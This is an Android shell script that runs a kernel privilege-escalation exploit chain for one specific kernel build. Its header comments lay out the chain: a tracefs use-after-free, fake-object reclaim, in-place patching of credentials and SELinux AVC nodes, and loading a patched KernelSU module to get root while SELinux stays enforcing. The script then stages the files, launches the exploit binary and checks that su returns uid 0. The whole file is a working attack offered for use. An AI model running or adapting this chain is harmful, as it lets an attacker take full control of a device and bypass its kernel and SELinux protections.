#!/system/bin/sh
# cve97935-run.sh — CVE-2026-97935 + CVE-2026-99163 tracefs enforcing=1 chain
# for HES-W00 kernel 6.12.81-android16-6-g890797cbdad4-abogki586174351-4k.
#
# Runs as shell (uid 2000) via chain.sh.  Full SELinux Enforcing=1 is kept the
# whole time (selinux_state is never written, no init_cred swap):
#   sched_blocked_reason slide -> pre-S1 fake H on controlled dgram skb ->
#   S1 hist clock=bogus named-trigger UAF, worker reclaims D with blocked
#   sendmsg ctl_buf -> T2 16B write: own cred uid/caps patched in place ->
#   close hist_vars & named_triggers -> AVC nodes (capability/sys_module,
#   system/module_load) patched -> init_module(ko_patch'd KSU LKM) ->
#   KSU escape_to_root_for_init puts this process in u:r:ksu:s0 ->
#   ksud stage/install/features + tracefs cleanup -> clean exit.
#
# Safety: once S1 has run on this boot, named_triggers held a dangling node until
# fake D reclaimed it; a failed/aborted run can never be retried on the same boot.
set -u
D=/data/local/tmp
KSU=$D/winpad-ksu
CH=$D/winpad-hb/cve97935
BIN=$CH/cve97935
KOPATCH=${CVE97935_KO_PATCH:-$KSU/ko_patch}
WORK=$D/winpad-97935
BUNDLE=$WORK/bundle
OUT=$WORK/out
RUNLOG=$WORK/run.log
MARK=$D/cve97935.log
HB_KERNEL=6.12.81-android16-6-g890797cbdad4-abogki586174351-4k
KERNEL=$(uname -r)
MGR_PKG=${1:-}
SELINUX_HIDE=${CVE97935_SELINUX_HIDE:-1}

say() { echo "[97935] $*"; }
fail() { say "$*"; echo "FLOW_RESULT=FAIL"; exit 1; }

need_reboot() {
  say "$*"
  say "本应用不会自动重启，请手动重启设备后再试"
  echo "REBOOT_REQUIRED=1" > "$MARK"
  echo "FLOW_RESULT=REBOOT_REQUIRED"
  exit 3
}

[ "$KERNEL" = "$HB_KERNEL" ] || fail "只适配内核 $HB_KERNEL，当前为 $KERNEL"
[ -x "$BIN" ] || fail "缺少引擎 $BIN"
[ -x "$KOPATCH" ] || fail "缺少 ko_patch $KOPATCH"
[ -r "$KSU/ksu-template.ko" ] || fail "缺少驱动 ksu-template.ko"
[ -r "$KSU/ksud" ] || fail "缺少 ksud"
[ -r "$KSU/syms.txt" ] || fail "缺少 syms.txt"

# Already loaded: nothing to do (chain.sh also checks this before us).
if grep -Eq '^(kernelsu|kernelsu_lkm) ' /proc/modules 2>/dev/null; then
  say "KernelSU 已加载"
  echo "FLOW_RESULT=OK"
  exit 0
fi

# Leftover parked cve97935 process from an earlier run: its sockets/skb hold D/H.
LEFTOVER=""
for p in /proc/[0-9]*; do
  c=$(cat "$p/comm" 2>/dev/null)
  case "$c" in
    cve97935) LEFTOVER="$LEFTOVER ${p#/proc/}" ;;
  esac
done
if [ -n "$LEFTOVER" ]; then
  if grep -q '^kernelsu ' /proc/modules 2>/dev/null; then
    echo "FLOW_RESULT=ALREADY"
    exit 0
  fi
  need_reboot "检测到残留的 97935 进程（pid:$LEFTOVER），本次开机已触发过链，禁止重跑"
fi

BID=$(cat /proc/sys/kernel/random/boot_id 2>/dev/null)
if [ -n "$BID" ] && [ -f "$WORK/armed" ] && [ "$(cat "$WORK/armed" 2>/dev/null)" = "$BID" ]; then
  need_reboot "本次开机（boot_id=$BID）已经执行过 97935，禁止重复触发"
fi

mkdir -p "$BUNDLE" "$OUT" /data/local/tmp/cve97935
chmod 777 "$BUNDLE" "$OUT" /data/local/tmp/cve97935
rm -f "$MARK" "$BUNDLE"/* "$OUT"/* "$RUNLOG" 2>/dev/null

cp -f "$KSU/ksu-template.ko" "$BUNDLE/manager.ko" || fail "复制驱动失败"
cp -f "$KSU/syms.txt" "$BUNDLE/syms.txt" || fail "复制符号表失败"
cp -f "$KSU/ksud" "$BUNDLE/ksud" || fail "复制 ksud 失败"
cp -f "$KOPATCH" "$BUNDLE/kopatch" || fail "复制 ko_patch 失败"
chmod 644 "$BUNDLE/manager.ko" "$BUNDLE/syms.txt"
chmod 755 "$BUNDLE/kopatch" "$BUNDLE/ksud"

FLAVOR=""
case "${2:-}" in
  ksu) FLAVOR=ksu ;;
  next) FLAVOR=next ;;
  sukisu) FLAVOR=nova ;;
esac
case "$MGR_PKG" in
  me.weishu.kernelsu) FLAVOR=ksu ;;
  com.rifsxd.ksunext) FLAVOR=next ;;
  com.sukisu.nova) FLAVOR=nova ;;
esac
{
  echo "RELEASE=$KERNEL"
  echo "FLAVOR=$FLAVOR"
  echo "ID=cve97935-$KERNEL"
} > "$BUNDLE/meta"

[ -n "$BID" ] && echo "$BID" > "$WORK/armed"

say "管理器包名：$MGR_PKG"
say "内核 $KERNEL"
say "安全策略：全程保持 SELinux Enforcing=1（不写 selinux_state）；单次尝试，失败须重启"
say "启动 97935 引擎（预热 fake H -> S1 UAF -> T2 写 cred/AVC -> init_module）…"

CVE97935_ENFORCING=1 \
CVE97935_MANAGER_PKG="$MGR_PKG" \
CVE97935_CPU_A="${CVE97935_CPU_A:-6}" \
CVE97935_CPU_B="${CVE97935_CPU_B:-2}" \
SELINUX_HIDE="$SELINUX_HIDE" \
"$BIN" --enforcing --bundle "$BUNDLE" --out "$OUT" > "$RUNLOG" 2>&1 &
EPID=$!

# Wait up to 120 s.  NEVER kill a parked cve97935 process: killing it frees fake
# D/H memory while kernel lists may still reference them -> kernel panic.
i=0
while [ "$i" -lt 1200 ]; do
  if ! kill -0 "$EPID" 2>/dev/null; then
    break
  fi
  sleep 0.1
  i=$((i + 1))
done

tail -60 "$RUNLOG" 2>/dev/null

if kill -0 "$EPID" 2>/dev/null; then
  say "引擎仍在运行（可能已挂起保护现场），请勿强杀该进程"
  need_reboot "97935 引擎超时未退出（pid=$EPID）"
fi

wait "$EPID" 2>/dev/null
ERC=$?
say "引擎退出码：$ERC"

for f in "$OUT"/ksu-install.log "$OUT"/ksu-features.log; do
  if [ -s "$f" ]; then
    say "读取 $(basename "$f")："
    tail -10 "$f" 2>/dev/null | sed 's/^/    /'
  fi
done

ENF=$(cat /sys/fs/selinux/enforce 2>/dev/null)
if [ "$ENF" != "1" ]; then
  say "警告：SELinux enforce=$ENF（预期为 1）"
fi

KSU_MOD=$(grep -Ec '^(kernelsu|kernelsu_lkm) ' /proc/modules 2>/dev/null)
if [ "$KSU_MOD" -lt 1 ]; then
  say "KernelSU 模块未加载（日志见 $RUNLOG）"
  need_reboot "97935 提权未完成（引擎 exit=$ERC）"
fi

say "KernelSU 模块已加载：$(grep -E '^(kernelsu|kernelsu_lkm) ' /proc/modules | head -1)"

# Verify shell su access (allow_shell=1 + su_compat=1).  App runs in ksu domain
# rules via su entry; give apply_kernelsu_rules a moment to settle.
SU_OK=0
j=0
while [ "$j" -lt 20 ]; do
  SUD=$(/system/bin/timeout 5 /system/bin/su -c 'id' 2>/dev/null)
  case "$SUD" in
    *uid=0*) SU_OK=1; break ;;
  esac
  sleep 0.3
  j=$((j + 1))
done
if [ "$SU_OK" = "1" ]; then
  say "su 验证通过：$SUD"
else
  say "提示：模块已加载，shell 调用 su 暂未通过，请在管理器中确认授权"
fi
say "临时 Root：重启后失效；禁止执行 ksud unload"
echo "FLOW_RESULT=OK"
exit 0
